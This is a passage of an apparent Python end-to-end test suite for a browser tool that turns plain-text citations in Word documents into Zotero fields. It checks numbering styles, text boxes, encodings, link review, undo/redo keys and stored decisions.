    fields = [f for f in zotero_fields(doc) if not f['deleted']]
    p.check('each is written as raised as it was', [[f['text'], f['json']['properties']['formattedCitation'], [c['uris'][0].rsplit('/', 1)[1] for c in f['json']['citationItems']]] for f in fields],
            [['1', '\\super 1\\nosupersub{}', ['SMITH020']], ['2,3', '\\super 2,3\\nosupersub{}', ['JONES20B', 'BROWN019']], ['3', '\\super 3\\nosupersub{}', ['BROWN019']]])
    ins = [e for e in doc.getElementsByTagNameNS(W, 'ins')]
    p.check('... every run of them', [all(r.getElementsByTagNameNS(W, 'vertAlign') for r in e.getElementsByTagNameNS(W, 'r') if r.getElementsByTagNameNS(W, 't')) for e in ins], [True] * 3)
    p.check('... and the text reads as it did', [visible_text(q) for q in paragraphs(doc)][:2], ['Erosion was measured1, and transport2,3 in rock.', 'An area of 5 m2 was seen3.'])

    await take(p, 'Report…')
    await p.need("document.getElementById('zfReportView').contentDocument.querySelector('footer')", 'the report')
    p.check('the report says how the numbers cite', await p.ev("[...document.getElementById('zfReportView').contentDocument.querySelectorAll('.facts tr')].map((r) => [...r.cells].map((c) => c.textContent)).filter(([k]) => k.startsWith('Numbers'))"), [['Numbers cite as', 'raised numbers']])
    await p.press(act('reportClose'))

    # --- the way chosen by hand ---------------------------------------------------
    await choose_option(p, 'zfNumbers', 'none')
    await analyse_again(p)
    p.check('with no number a citation there is none, and what there may be is said', [await p.ev("ZFPage.getState().run.works.size"), 'Numbers of the reference list stand in the text in another way than was looked for: see Numbered citations, under Matching.' in await p.ev("document.getElementById('zfReview').textContent"), await p.ev(FOUND)],
            [0, True, 'The numbers of 3 entries of the reference list stand in the text as raised numbers. If they are citations, choose that.'])
    await choose_option(p, 'zfNumbers', 'raised')
    await analyse_again(p)
    p.check('chosen, they are read again', await p.ev("ZFPage.getState().run.works.size"), 3)
    await open_fixture(p, 'more.docx', make_docx([['Erosion was measured', ('1', 'raised'), ', and more', ('7', 'raised'), '.'], *LIST], headings=(1,), numbered=(2, 3, 4)))
    await analyse(p)
    await save(p)
    p.check('one that stays text is raised in the tab Saved as well', await p.ev("[...document.querySelectorAll('.zf-left li b')].map((b) => b.innerHTML)"), ['<sup>7</sup>'])
    await take(p, 'CSV')
    await p.need(f"{STATUS}.startsWith('Saved more_zoterify.csv')", 'the CSV file')
    p.check('... and in plain text by the raised figures there are', [row[1] for row in csv.reader(io.StringIO((await p.saved())[1].decode('utf-8-sig')))][1:3], ['¹', '⁷'])
    await p.reload()
    p.check('the choice is kept', await p.ev("document.getElementById('zfNumbers').value"), 'raised')
    await choose_option(p, 'zfNumbers', 'auto')

    # --- numbers of two kinds, and a decision that leaves few of the one that cites ---------------
    texts = ['Erosion was measured [1], and transport [2]; flow as well [3].', ['The slab', ('1', 'raised'), ' is thin, and the rock', ('2', 'raised'), ' is not.'], 'References',
             SMITH, 'Zorn Q, 2011. A thing unknown. Nowhere Press.', 'Yttre W, 2012. Another thing unknown. Nowhere Press.', BROWN]
    await open_fixture(p, 'two.docx', make_docx(texts, headings=(2,), numbered=(3, 4, 5, 6)))
    await analyse(p)
    p.check('of two kinds of numbers the one with more of the list cites, and the other is told of', await p.ev(f"[{STANDS}, {FOUND}]"), [{'[1]': 'matched', '[2]': 'none', '[3]': 'none'},
            'This document cites with [3] in square brackets: 3 references. Besides, the numbers of 2 entries of the reference list stand in the text as raised numbers. If they are citations, choose that.'])
    for label in ('[2]', '[3]'):
        await p.press(card(label, act('notCitation')))
    await p.says('... still when most of them are said to be no citations', f"[{STANDS}, ZFPage.getState().run.style]", [{'[1]': 'matched'}, 'square'])

    # --- in round brackets ------------------------------------------------------------------
    rounds = ['Erosion was measured (1), and transport (2, 3); see Eq. (4).', 'It has two parts: (1) the buffer and (2) the rock.', *LIST]
    await open_fixture(p, 'round.docx', make_docx(rounds, headings=(2,), numbered=(3, 4, 5)))
    await analyse(p)
    p.check('numbers in round brackets are found out as well', await p.ev(f"[{LINKS}, {FOUND}]"), [{'[1]': 'SMITH020', '[2]': 'JONES20B', '[3]': 'BROWN019'}, 'This document cites with (3) in round brackets: 3 references.'])
    _, data = await save(p)
    p.check('... and written so', [[f['text'], f['json']['properties']['formattedCitation']] for f in zotero_fields(part(opened(data))) if not f['deleted']], [['(1)', '(1)'], ['(2, 3)', '(2, 3)']])


# ---------------------------------------------------------------------------
# What is in no paragraph of the text
# ---------------------------------------------------------------------------

async def part_apart(p):
    await p.ev(KEEP_JOB)
    texts = ['Copper corrodes (Jones 2020), as is seen.', 'And a line.', 'References', SMITH, JONES, BROWN, 'Uncited U, 2001. Never cited anywhere. Nowhere Press.']
    given = make_docx(texts, headings=(2,), boxes={0: 'In a box (Smith 2020).'}, header='At the head (Brown 2019)')
    await open_fixture(p, 'boxes.docx', given)
    await analyse(p)
    p.check('what stands in a text box or a header is no reference of the text', await p.ev(STANDS), {'Jones 2020': 'matched'})
    p.check('... but is told of', await p.ev("document.querySelector('.zf-far-note').textContent"), 'Saved now, 1 of the 1 citation in the text becomes a Zotero citation. 2 more are in text boxes, headers or footers, and stay text.')
    p.check('... and its entry is cited', await p.ev("ZFPage.getState().run.uncited.map((e) => e.text.split(',')[0])"), ['Uncited U'])
    _, data = await save(p)
    p.check('the copy says it too: in the tab Saved', await p.ev("[...document.querySelectorAll('#zfSaved section')].filter((e) => e.textContent.startsWith('In text boxes')).map((e) => [...e.querySelectorAll('li')].map((li) => li.textContent))"),
            [['(Smith 2020) text box', '(Brown 2019) header']])
    lines = [line for lines in comment_texts(opened(data).read('word/comments.xml'), 'Zoterify').values() for line in lines]
    p.check('... and in the summary', [line for line in lines if line.startswith('Not converted')], ['Not converted: 2 citations in text boxes, headers and footers: (Smith 2020) | (Brown 2019).'])
    xml, was = (opened(x).read('word/document.xml').decode() for x in (data, given))
    box = re.compile(r'<mc:AlternateContent>.*?</mc:AlternateContent>', re.S)
    p.check('the box, in the paragraph of a citation, is as it was', [box.findall(xml), len(box.findall(was))], [box.findall(was), 1])
    p.check('... and it would be found if it were not', await p.ev(with_fault(DOC, "(s) => s.replace('In a box', 'In the box')")), [REJECTED])
    await take(p, 'Report…')
    p.check('... and the report lists them', await p.ev("(() => { const d = new DOMParser().parseFromString(document.getElementById('zfReportView').srcdoc, 'text/html'); const h = [...d.querySelectorAll('h2')].find((e) => e.textContent.startsWith('In text boxes')); return h.nextElementSibling.nextElementSibling.textContent; })()"),
            '(Smith 2020), text box(Brown 2019), header')
    await p.press(act('reportClose'))
    await p.give(('only.docx', make_docx(['Nothing here.'], boxes={0: 'In a box (Smith 2020).'})))
    await analyse(p)
    p.check('a document with a citation nowhere else is said to have it there', [re.sub(r' \(\d+\.\d s\)', '', await p.ev(STATUS)), 'this page reads those, and does not change them' in await p.ev("document.getElementById('zfReview').textContent")],
            ['No plain-text citation was found in the document. In its text boxes, headers and footers there is one, which this page does not convert.', True])


# ---------------------------------------------------------------------------
# What a citation tells Zotero, and documents written in other ways
# ---------------------------------------------------------------------------

def told(data):
    """What each new citation of a copy says: its text, and of each work the key and what is said of it."""
    out = []
    for f in zotero_fields(part(opened(data))):
        if not f['deleted']:
            works = [[c['uris'][0].rsplit('/', 1)[1]] + [f'{k}: {c[k]}' for k in ('prefix', 'label', 'locator', 'suffix') if k in c] for c in f['json']['citationItems']]
            out.append([f['text'], works, f['json']['properties'].get('unsorted', False)])
    return out


def in_document(data, old, new):
    """A document with a piece of its XML replaced; it must be there once."""
    def how(xml):
        assert xml.count(old.encode()) == 1, old
        return xml.replace(old.encode(), new.encode())
    return changed(data, 'word/document.xml', how)


async def part_told(p):
    good = 'ZFPage.getState().saved.faults'
    texts = ['It is shown (see Smith 2020, Figure 3-64; Smith 2020, p. 12).', 'It is so (Garcia and Lopez 2021, pp. 4, 7–9), as was seen (Brown 2019, cited in Jones 2020).', 'References', SMITH, JONES, BROWN,
             'Garcia A, Lopez B, 2021. Radionuclide sorption on bentonite. Journal 2.']
    await open_fixture(p, 'told.docx', make_docx(texts, headings=(2,)))
    await analyse(p)
    before = await p.ev('Date.now()')
    _, data = await save(p)
    p.check('a citation tells Zotero the places, a work twice where it is cited twice, and where the order is not to be changed', told(data), [
        ['(see Smith 2020, Figure 3-64; Smith 2020, p. 12)', [['SMITH020', 'prefix: see', 'label: figure', 'locator: 3\\-64'], ['SMITH020', 'label: page', 'locator: 12']], True],
        ['(Garcia and Lopez 2021, pp. 4, 7–9)', [['GARCI021', 'label: page', 'locator: 4, 7–9']], False],
        ['(Brown 2019, cited in Jones 2020)', [['BROWN019'], ['JONES20B', 'prefix: cited in']], True]])
    p.check('... and the copy is as it should be', await p.ev(good), [])
    when = part(opened(data)).getElementsByTagNameNS(W, 'ins')[0].getAttributeNS(W, 'date')
    p.check('a change has the time of the clock on the wall, which is how Word writes it', [when.endswith('Z'), await p.ev(f"(() => {{ const [, y, mo, d, h, m, s] = /^(\\d+)-(\\d+)-(\\d+)T(\\d+):(\\d+):(\\d+)Z$/.exec('{when}').map(Number); const t = new Date(y, mo - 1, d, h, m, s).getTime(); return t >= {before} - 1000 && t <= Date.now(); }})()")], [True, True])

    # --- a citation that Zotero keeps as a bookmark ------------------------------------------
    run = '<w:r><w:t xml:space="preserve">It was said (Smith 2020), and then (Brown 2019).</w:t></w:r>'
    marks = '<w:bookmarkStart w:id="{0}" w:name="{1}"/><w:r><w:t>{2}</w:t></w:r><w:bookmarkEnd w:id="{0}"/>'
    kept = marks.format(5, 'ZOTERO_BREF_abcDEF123456', '(Smith 2020)')
    other = marks.format(6, 'Mine', '(Brown 2019)')
    text = '<w:r><w:t xml:space="preserve">{}</w:t></w:r>'.format
    await p.give(('marks.docx', in_document(make_docx(['It was said (Smith 2020), and then (Brown 2019).']), run, text('It was said ') + kept + text(', and then ') + other + text('.'))))
    await analyse(p)
    p.check('a citation kept as a bookmark is Zotero\'s already, and one in a bookmark of another kind is not', await p.ev(STANDS), {'Brown 2019': 'matched'})
    _, data = await save(p)
    xml = opened(data).read('word/document.xml').decode()
    p.check('... and is left as it is', [kept in xml, [t for t, *_ in told(data)], await p.ev(good)], [True, ['(Brown 2019)'], []])
    await p.give(('open.docx', in_document(make_docx(['It was said (Smith 2020), and then (Brown 2019).']), run, text('It was said ') + kept.replace('<w:bookmarkEnd w:id="5"/>', '') + text(', and then ') + other + text('.'))))
    await analyse(p)
    p.check('... but a bookmark that does not end in the paragraph hides nothing of it', await p.ev(STANDS), {'Smith 2020': 'matched', 'Brown 2019': 'matched'})

    # --- a document in UTF-16 --------------------------------------------------------------------
    plain = make_docx(['Lera sväller (Smith 2020) i vatten 𝛼.'])
    for how in ('utf-16-le', 'utf-16-be'):
        await p.give((f'{how}.docx', changed(plain, 'word/document.xml', lambda b, how=how: ('\ufeff' + b.decode().replace('encoding="UTF-8"', 'encoding="UTF-16"')).encode(how))))
        await analyse(p)
        _, data = await save(p)
        xml = opened(data).read('word/document.xml')
        p.check(f'a document in {how.upper()} is read, and the copy is in UTF-8 and says so', [xml.decode().split('?>')[0].split('encoding=')[1].split('"')[1], visible_text(paragraphs(part(opened(data)))[0]), [t for t, *_ in told(data)], await p.ev(good)],
                ['UTF-8', 'Lera sväller (Smith 2020) i vatten 𝛼.', ['(Smith 2020)'], []])

    # --- a list numbered by a list style ---------------------------------------------------------
    level = '<w:lvl w:ilvl="0"><w:start w:val="1"/><w:numFmt w:val="decimal"/><w:lvlText w:val="[%1]"/></w:lvl>'
    numbering = (f'<w:numbering xmlns:w="{W}"><w:abstractNum w:abstractNumId="3"><w:multiLevelType w:val="multilevel"/><w:numStyleLink w:val="RefList"/></w:abstractNum>'
                 f'<w:abstractNum w:abstractNumId="4"><w:multiLevelType w:val="multilevel"/><w:styleLink w:val="RefList"/>{level}</w:abstractNum>'
                 '<w:num w:numId="7"><w:abstractNumId w:val="3"/></w:num><w:num w:numId="8"><w:abstractNumId w:val="4"/></w:num></w:numbering>')
    style = b'<w:style w:type="numbering" w:styleId="RefList"><w:name w:val="RefList"/><w:pPr><w:numPr><w:numId w:val="8"/></w:numPr></w:pPr></w:style></w:styles>'
    styled = changed(make_docx(['It swells [1], and water flows [3].', *LIST], headings=(1,), numbered=(2, 3, 4)), 'word/numbering.xml', lambda _: numbering.encode())
    await p.give(('style.docx', changed(styled, 'word/styles.xml', lambda b: b.replace(b'</w:styles>', style))))
    await analyse(p)
    p.check('the numbers of a list that has them from a list style are its entries\'', await p.ev(LINKS), {'[1]': 'SMITH020', '[3]': 'BROWN019'})

    # --- characters that take two units ----------------------------------------------------------------
    # (whichever way a text is cut short, one of these two would be cut in the middle of one)
    for lead in ('', 'x'):
        long = lead + '𝛼' * 400
        await p.give((f'long{lead}.docx', make_docx([f'It is so (Zzyzx 1999, {long}) here (Smith 2020).', 'References', f'Uncited U, 2001. {long}', SMITH], headings=(1,))))
        await analyse(p)
        _, data = await save(p)
        xml = opened(data).read('word/comments.xml').decode()
        p.check(f'a text cut short in a comment ends with a whole character{" here too" if lead else ""}', [await p.ev(good), '𝛼…' in xml, '\ufffd' in xml], [[], True, False])


# ---------------------------------------------------------------------------
# The links looked over
# ---------------------------------------------------------------------------

async def part_looked(p):
    rows = "[...document.querySelectorAll('#zfLinked tbody tr')].map((r) => r.querySelector('b').textContent)"
    box = lambda label: f"([...document.querySelectorAll('#zfLinked tbody tr')].find((r) => r.querySelector('b').textContent === {json.dumps(label)}).querySelector('.zf-look input'))"
    far = "[document.getElementById('zfLooked').textContent, document.getElementById('zfLookAll').hidden ? '' : document.getElementById('zfLookAll').textContent]"
    await open_fixture(p)
    await analyse(p)
    await tab(p, 'linked')
    first = await p.ev(rows)
    p.check('no link is looked over yet', await p.ev(far), ['0 of 9 looked over', 'Mark all 9'])
    await p.enter(box('Garcia & Lopez 2021'), ' ')
    await p.says('one looked over is ticked, and what is left said', f"[{far}, {STATUS}, {box('Garcia & Lopez 2021')}.checked]", [['1 of 9 looked over', 'Mark all 8'], 'Garcia & Lopez 2021: looked over. 8 links left to look over.', True])
    p.check('... where it was, the keyboard on it', await p.ev(f"[{rows}, document.activeElement === {box('Garcia & Lopez 2021')}]"), [first, True])
    await p.press(seen('undo'))
    await p.says('Undo takes the tick off', far, ['0 of 9 looked over', 'Mark all 9'])
    await p.press(seen('redo'))
    await p.says('... and Redo puts it on', far, ['1 of 9 looked over', 'Mark all 8'])
    await p.press('#zfExport')
    p.check('... of which a file can be made, though nothing else is decided', await p.ev("[...document.querySelectorAll('#zfExportMenu button')].filter((b) => b.textContent.startsWith('Decisions')).map((b) => b.disabled)"), [False])
    await p.key('Escape')
    await choose_option(p, 'zfLinkedKind', 'look')
    p.check('those to look over alone', [len(await p.ev(rows)), await p.ev("document.getElementById('zfLinkedKind').selectedOptions[0].textContent")], [8, 'To look over (8)'])
    await choose_option(p, 'zfLinkedKind', 'number')
    p.check('... or those of one kind, which the button beside says', await p.ev(far), ['1 of 9 looked over', 'Mark these 4'])
    await p.press('#zfLookAll')
    await p.says('all of one kind marked at once', f"[{far}, {STATUS}, {UNDO}]", [['5 of 9 looked over', ''], '4 links looked over. 4 links left to look over.', ['4 links: looked over', ['Undo']]])
    await choose_option(p, 'zfLinkedKind', '')
    await p.press(seen('undo'))
    await p.says('... and taken back at once', far, ['1 of 9 looked over', 'Mark all 8'])
    await p.press('#zfLinkedText')
    await p.type('Lane')
    await p.says('of one alone there is only its own box to tick', far, ['1 of 9 looked over', ''])
    await p.ev("(() => { const f = document.getElementById('zfLinkedText'); f.value = ''; f.dispatchEvent(new Event('input', { bubbles: true })); })()")

    # --- in another order ----------------------------------------------------------
    head = lambda by: f"#zfLinked .zf-sort[data-by=\"{by}\"]"
    order = "[...document.querySelectorAll('#zfLinked thead th')].map((e) => e.getAttribute('aria-sort')).filter(Boolean)"
    await p.press(head('ref'))
    await p.says('a heading sorts by what is under it', f"[{rows}, {order}, document.activeElement.dataset.by]", [
        ['Bildtgård 2010', 'Brown 2019', 'Garcia & Lopez 2021', 'Jones 2020', 'Lane 2014', 'Öhman et al. 2014', 'SKB R-13-25', 'SKB R-19-01', 'Smith 2020'], ['ascending'], 'ref'])
    await p.press(head('ref'))
    await p.says('... pressed again the other way round', f"[{rows}.slice(0, 2), {order}]", [['Smith 2020', 'SKB R-19-01'], ['descending']])
    await p.press(head('ref'))
    await p.says('... and a third time as in the document', f"[{rows}, {order}]", [first, []])
    await p.press(head('look'))
    await p.says('... by what is looked over', f"{rows}.at(-1)", 'Garcia & Lopez 2021')
    await p.enter(box('Smith 2020'), ' ')
    await p.says('... where one ticked goes to the others that are, and the keyboard with it', f"[{rows}.slice(-2), document.activeElement === {box('Smith 2020')}]", [['Smith 2020', 'Garcia & Lopez 2021'], True])
    await p.press(seen('undo'))
    await p.need(f"{rows}.at(-2) !== 'Smith 2020'", 'the tick taken off')
    await tab(p, 'all')
    state = "#zfAll .zf-sort[data-by=\"state\"]"
    await p.press(state)
    await p.says('All citations are sorted by themselves', "[[...document.querySelectorAll('#zfAll tbody tr')][0].cells[2].textContent, [...document.querySelectorAll('#zfAll thead th')].map((e) => e.getAttribute('aria-sort')).filter(Boolean)]", ['choose', ['ascending']])

    # --- kept, and of a link of one's own ----------------------------------------------
    await p.reload()
    await open_fixture(p)
    await analyse(p)
    await tab(p, 'linked')
    p.check('what was looked over is so at the next visit', await p.ev(f"[{far}, {box('Garcia & Lopez 2021')}.checked]"), [['1 of 9 looked over', 'Mark all 8'], True])
    await tab(p, 'review')
    await p.press(card('Nilsson 2015', act('choose')))
    await tab(p, 'linked')
    p.check('a link of one\'s own choice needs no looking over', [await p.ev(far), await p.ev("[...document.querySelectorAll('#zfLinked tbody tr')].find((r) => r.textContent.includes('Nilsson')).cells[0].textContent")], [['2 of 10 looked over', 'Mark all 8'], 'yours'])
    await take(p, 'Report…')
    page = "document.getElementById('zfReportView').contentDocument"
    await p.need(f"{page}.querySelector('footer')", 'the report')
    p.check('... in the report too', await p.ev(f"['Nilsson 2015', 'Garcia & Lopez 2021', 'Smith 2020'].map((l) => [...{page}.querySelectorAll('.rows tr')].find((r) => r.cells[0].textContent === l).cells[4].textContent)"), ['yes', 'yes', 'no'])
    await p.press(act('reportClose'))
    await p.press('#zfLookAll')
    await p.says('with every one of them done it says so', f"[{far}, {STATUS}]", [['All looked over', ''], '8 links looked over. Every link has been looked over.'])

    # --- two references to one item --------------------------------------------------------
    await p.give(('same.docx', make_docx(['Water flows (Brown 2019), as is known (SKB R-19-01).', 'It swells (Smith 2020).'])))
    await analyse(p)
    await tab(p, 'linked')
    p.check('two references that go to one item are pointed out', await p.ev("[[...document.getElementById('zfLinkedKind').options].map((o) => o.textContent)[2], [...document.querySelectorAll('.zf-same')].map((e) => e.textContent)]"),
            ['Several references to one item (2)', ['The same item as SKB R-19-01', 'The same item as Brown 2019']])
    await choose_option(p, 'zfLinkedKind', 'same')
    p.check('... and can be looked at alone', await p.ev(rows), ['Brown 2019', 'SKB R-19-01'])


# ---------------------------------------------------------------------------
# Undo, Redo, and the keys that work everywhere
# ---------------------------------------------------------------------------

async def part_again(p):
    await open_fixture(p)
    await p.key('Enter', mods=META)
    await p.need(DONE, 'the analysis')
    p.check('Cmd-Enter analyses', await p.ev(CARDS), ['Nilsson 2015', 'Stone et al. 2017', 'Zzyzx 1999'])
    await p.press(card('Stone et al. 2017', act('dismiss')))
    await p.press(named('#zfReview', 'Leave all 2 as text'))
    two = f"[({STANDS})['Stone et al. 2017'], ({STANDS})['Zzyzx 1999']]"
    await p.says('all that was not found left as text in one press', f"[{two}, {STATUS}, {UNDO}]", [['left', 'left'], '2 references left as text. 1 to go through.', ['2 references: left as text', ['Undo']]])
    p.check('... with nothing taken back there is no Redo to see', await p.ev(f"getComputedStyle(document.querySelector('{act('redo')}')).visibility"), 'hidden')
    stands = f"(() => {{ const r = {seen('undo')}.getBoundingClientRect(); return [r.left, r.top]; }})()"
    at = await p.ev(stands)
    await p.key('z', mods=META)
    await p.says('... taken back by Cmd-Z in one step, and there to be made again', f"[{two}, {STATUS}, {UNDO}]", [['dismissed', 'none'], '2 references: taken back. 3 to go through.', ['Stone et al. 2017: none of the items', ['Undo', 'Redo']]])
    p.check('... with Undo where it was, for the next press', await p.ev(stands), at)
    await p.key('z', mods=META | SHIFT)
    await p.says('Shift-Cmd-Z does it', f"[{two}, {STATUS}, {UNDO}]", [['left', 'left'], '2 references: left as text, again. 1 to go through.', ['2 references: left as text', ['Undo']]])
    await p.key('z', 'z', mods=CTRL)
    await p.says('Ctrl-Z twice: as it was at first', f"[{two}, {UNDO}]", [['year', 'none'], ['', ['Redo']]])
    await p.key('y', mods=META)
    p.check('Cmd-Y, a key of the browser\'s own on a Mac, does nothing here', await p.settle(UNDO, None, 0.3), ['', ['Redo']])
    await p.key('y', mods=CTRL)
    await p.says('Ctrl-Y makes the first again', f"[{two}, {UNDO}]", [['dismissed', 'none'], ['Stone et al. 2017: none of the items', ['Undo', 'Redo']]])
    await p.press(card('Nilsson 2015', act('choose')))
    await p.says('another decision, and what was taken back is gone', UNDO, ['Nilsson 2015: linked', ['Undo']])
    await p.press(seen('undo'))
    await p.press(seen('undo'))
    await p.says('the keyboard is on the card that came back, and there is no more to take back', f"[{UNDO}, {ON}, {seen('undo')}.getAttribute('aria-disabled')]", [['', ['Redo']], 'Stone et al. 2017', 'true'])
    await p.press(seen('undo'))
    await p.key('u')
    p.check('... Undo does nothing then', await p.ev(f"[{UNDO}, {STATUS}]"), [['', ['Redo']], 'Stone et al. 2017: taken back. 3 to go through.'])
    await p.press(seen('redo'))
    await p.enter(seen('redo'))
    await p.says('the button that made the last one again keeps the keyboard, and stays in sight for it', f"[{UNDO}, document.activeElement.textContent, document.activeElement.getAttribute('aria-disabled'), getComputedStyle(document.activeElement).visibility]", [['Nilsson 2015: linked', ['Undo']], 'Redo', 'true', 'visible'])

    # --- in a box with words in it the keys are the box's -------------------------------
    await p.press(card('Zzyzx 1999', '.zf-search input'))
    await p.type('jones')
    await p.key('z', mods=META)
    p.check('Cmd-Z in a box with words in it is the box\'s own', await p.ev(UNDO), ['Nilsson 2015: linked', ['Undo']])
    await p.ev(f"(() => {{ const f = {card('Zzyzx 1999', '.zf-search input')}; f.value = ''; f.dispatchEvent(new Event('input', {{ bubbles: true }})); }})()")
    await p.key('z', mods=META)
    await p.says('... in an empty one it is the page\'s', f"[({STANDS})['Nilsson 2015'], {UNDO}]", ['ambiguous', ['Stone et al. 2017: none of the items', ['Undo', 'Redo']]])
    await p.key('z', mods=META | SHIFT)
    await p.need(f"({STANDS})['Nilsson 2015'] === 'chosen'", 'the decision made again')

    # --- what is typed in a box counts, though the box has not been left ---------------------
    await unfold(p, 'zfAuthor')
    await p.press('#zfAuthor', count=3)
    await p.type('A. Reviewer')
    before = await p.ev('__saved.length')
    await p.ev("void window.addEventListener('keydown', (ev) => { window.__taken = ev.defaultPrevented; })")
    await p.key('s', mods=META | SHIFT)
    theirs = await p.ev('__taken')
    await p.key('s', mods=META)
    await p.need(f'__saved.length > {before} && !ZFPage.getState().busy', 'the save')
    _, data = await p.saved()
    p.check('Cmd-S saves, with what was just typed in a box, and the box keeps the keyboard',
            [sorted({e.getAttributeNS(W, 'author') for e in part(opened(data)).getElementsByTagNameNS(W, 'ins')}), await p.ev("[document.activeElement.id, document.getElementById('zfAuthor').value]")],
            [['A. Reviewer', 'Alice'], ['zfAuthor', 'A. Reviewer']])
    p.check('... and the browser does not save the page itself, as it does with Shift', [await p.ev('__taken'), theirs], [True, False])
    await tab(p, 'doc')
    await p.press('#zfMarks [data-mark="ok"]')
    await p.need("document.querySelector('.zf-here')", 'a card in the text')
    await unfold(p, 'zfNames')
    await p.press('#zfNames')
    await p.type('Data report: SKB R-19-01')
    await p.ev('void (window.__run = ZFPage.getState().run)')
    await p.key('Enter', mods=META)
    await p.need(f'{DONE} && ZFPage.getState().run !== window.__run', 'the next analysis')
    p.check('Cmd-Enter as well, and a card open in the text does not take the keyboard from the box', await p.ev("[ZFPage.getState().run.names.length, !!document.querySelector('.zf-here'), document.activeElement.id]"), [1, True, 'zfNames'])
    await p.press('#zfTab-review')
    p.check('... which to leave asks for no other analysis', await p.ev("[ZFPage.getState().changed, document.getElementById('zfAnalyse').classList.contains('secondary')]"), ['', True])
    await set_names(p, '')
    await take(p, 'Report…')
    await p.need("document.getElementById('zfReport').open", 'the report')
    n = await p.ev('__saved.length')
    await p.key('s', mods=META)
    await p.key('z', mods=META)
    await p.need('!ZFPage.getState().busy', 'what the keys have begun')
    p.check('with a box over the page they do nothing', await p.ev(f"[__saved.length, ({UNDO})[0]]"), [n, 'Nilsson 2015: linked'])
    await p.key('Escape')
    await p.says('... which Escape closes', "document.getElementById('zfReport').open", False)

    # --- while there is no analysis, and while one is made ------------------------------------
    await p.give(('fixture.docx', fixture('fixture.docx')))
    await p.key('z', mods=META)
    p.check('with a file opened anew there is nothing to take a step back in', await p.ev(f"[{STATUS}, ZFPage.getState().book.entries().length]"), ['Press Analyse.', 2])
    await analyse(p)
    p.check('... and the decisions are there with the next analysis', await p.ev(f"[{two}, ({STANDS})['Nilsson 2015']]"), [['dismissed', 'none'], 'chosen'])
    await p.ev(during('ZFMatch', 'prepareSearch', f"{card('Zzyzx 1999', act('notCitation'))}.click()", 'ZFPage.analyse()'))
    p.check('said not to be a citation while an analysis is made, it is none in that', await p.ev(f"[({STANDS})['Zzyzx 1999'], [...ZFPage.getState().run.aside.values()].map((a) => a.label)]"), [None, ['Zzyzx 1999']])


# ---------------------------------------------------------------------------
# What the browser keeps
# ---------------------------------------------------------------------------
IN_LIST = "[...document.querySelectorAll('#zfKeptList li')].map((li) => [li.querySelector('b').textContent, li.querySelector('span').textContent.replace(/\\d+ \\w+ \\d{4}/, 'DAY'), li.querySelector('button').textContent])"
STATE = lambda section: f"document.querySelector('#sec-{section} .zf-sec-state').textContent"


async def part_kept(p):
    await open_fixture(p)
    await analyse(p)
    await p.press(card('Zzyzx 1999', act('leave')))
    await p.press(card('Nilsson 2015', act('choose')))
    await open_fixture(p, 'second.docx', make_docx(['Swelling was measured again (Nilsson 2015).']))
    await analyse(p)
    await p.press(act('refuseOffer'))
    await p.press(f"({card('Nilsson 2015')}.querySelectorAll('[data-on-click=\"zf:choose\"]')[1])")
    await p.need(f"{KEPT} === 'Kept: 3 decisions about 2 documents.'", 'what is kept')
    p.check('a folded section says that things are kept', await p.ev(STATE('keep')), 'kept')
    await unfold(p, 'zfKeep')
    await p.ev("void (HTMLDialogElement.prototype.showModal = ((own) => function () { window.__rows = document.querySelectorAll('#zfKeptList li').length; own.call(this); })(HTMLDialogElement.prototype.showModal))")
    await p.enter(act('showKept'))
    await p.need("document.getElementById('zfKept').open", 'the box')
    p.check('the box with what is kept is shown when it has it, and does not grow under the hand', await p.ev('window.__rows'), 2)
    await p.says('all that is kept is listed, the latest first', f"[document.getElementById('zfKept').open, {IN_LIST}]", [True, [['second.docx', '1 decision, DAY', 'Forget'], ['fixture.docx', '2 decisions, DAY', 'Forget']]])
    await p.enter("(document.querySelectorAll('#zfKeptList button')[1])")
    await p.says('one forgotten stays in the list, with the way back, and the keyboard on it', f"[{IN_LIST}, document.activeElement.textContent]", [[['second.docx', '1 decision, DAY', 'Forget'], ['fixture.docx', 'forgotten', 'Put back']], 'Put back'])
    p.check('... and is no longer in the browser', await p.ev("ZFKeep.documents().then((d) => d.map((x) => x.name))"), ['second.docx'])
    await p.key('Enter')
    await p.says('put back, it is', f"[{IN_LIST}, document.activeElement.textContent]", [[['second.docx', '1 decision, DAY', 'Forget'], ['fixture.docx', '2 decisions, DAY', 'Forget']], 'Forget'])
    p.check('... with its decisions', await p.ev("ZFKeep.documents().then((d) => d.find((x) => x.name === 'fixture.docx').entries.map((e) => [e.label, e.how]))"), [['Zzyzx 1999', 'left'], ['Nilsson 2015', 'chosen']])
    await p.press('#zfForgetAll')
    await p.says('all of it forgotten', f"[{IN_LIST}.map((r) => r[1]), document.getElementById('zfForgetAll').disabled, {KEPT}]", [['forgotten', 'forgotten'], True, 'nothing'])
    p.check('... what is open goes on as it is', await p.ev(f"({STANDS})['Nilsson 2015']"), 'chosen')
    await p.key('Escape')
    await p.says('Escape closes it; the button that opened it is gone with what was kept, and its section has the keyboard', "[document.getElementById('zfKept').open, document.activeElement.parentNode.id]", [False, 'sec-keep'])

    # --- the setting off, and on again ------------------------------------------------------
    await p.press(act('undo'))
    await p.press(act('redo'))
    await p.need(f"{KEPT} === 'Kept: 1 decision about 1 document.'", 'the decision, kept anew')
    x, y = await p.spot(act('showKept'))
    await p.mouse('mouseMoved', x, y)
    await p.mouse('mousePressed', x, y)
    await p.ev(f"(async () => {{ window.__under = {seen('showKept')}; await ZFUi.renderKept(); }})()")
    p.check('what is kept is not drawn anew under a hand that holds its button', await p.ev('window.__under.isConnected'))
    await p.mouse('mouseReleased', x, y)
    await p.need("document.getElementById('zfKept').open && !window.__under.isConnected", 'the box, and what is kept drawn after it')
    await p.key('Escape')
    await tick(p, False, 'zfKeep')
    await p.says('the setting off, nothing is kept, and the folded section says so', f"[{KEPT}, {STATE('keep')}]", [f'{NONE_KEPT} What was kept has been forgotten.', 'nothing kept'])
    p.check('... and the page asks before it is left with the decisions about what is open', await p.ev('[...ZFPage.getState().unkept]'), ['second.docx'])
    await p.press(act('putAllBack'))
    await p.says('Put it back is the way back from that', f"[document.getElementById('zfKeep').checked, {KEPT}, ZFPage.getState().unkept.size]", [True, 'Kept: 3 decisions about 2 documents.', 0])
    await p.press(act('undo'))
    await p.press(act('showKept'))
    await p.says('what was put back and is then undone was not forgotten', f"[document.getElementById('zfKept').open, {IN_LIST}]", [True, [['fixture.docx', '2 decisions, DAY', 'Forget']]])
    await p.key('Escape')
    await p.press(act('redo'))
